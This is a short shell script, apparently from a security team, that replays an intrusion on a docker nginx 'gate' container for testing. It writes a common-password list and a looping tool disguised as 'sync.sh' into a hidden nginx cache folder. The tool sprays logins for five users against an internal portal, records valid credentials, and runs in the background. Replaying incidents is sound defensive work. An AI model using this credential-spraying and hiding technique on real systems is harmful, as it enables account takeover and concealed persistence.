#!/bin/sh
# Security team (Ines): replays on our gate what was done in site 1's gate.
# Someone with a root shell in the gate leaves a small tool in a folder
# nginx can write and starts it. Run from the project folder.

# Number every output line, so each line can be pointed at by its number.
if [ -z "$NUMBERED" ]; then NUMBERED=1 sh "$0" "$@" | awk '{ printf "%2d| %s\n", NR, $0; fflush() }'; exit; fi

P="$(basename "$(pwd)")"   # stack name = project folder name
G="$P"-gate-1

if [ "$(docker inspect -f '{{.State.Running}}' "$G" 2>/dev/null)" != "true" ]; then
  echo "the gate is not running"; exit
fi
echo "someone with a root shell in the gate leaves a tool and starts it"
docker exec "$G" sh -c '
  d=/var/cache/nginx/proxy_temp/9; mkdir -p $d; cd $d
  printf "%s\n" Summer2026 Warehouse1 Welcome123 Copper-Meadow-41 Shift-0600 \
    Forklift7 Password1 Winter2026 Pallet-42 Dock-Door-3 > list.txt
  cat > sync.sh <<"TOOL"
cd /var/cache/nginx/proxy_temp/9
while true; do
  for u in anna minh li sam joy; do
    for p in $(cat list.txt); do
      if wget -q -O /dev/null --post-data "user=$u&password=$p" http://portal:8000/login 2>/dev/null; then
        grep -qx "$u:$p" out.txt 2>/dev/null || echo "$u:$p" >> out.txt
      fi
    done
  done
  sleep 2
done
TOOL
  touch out.txt'
docker exec -d "$G" sh /var/cache/nginx/proxy_temp/9/sync.sh
sleep 1
echo "the tool is running in the gate: $(docker top "$G" -o pid,args | grep -c '[s]ync.sh') process"
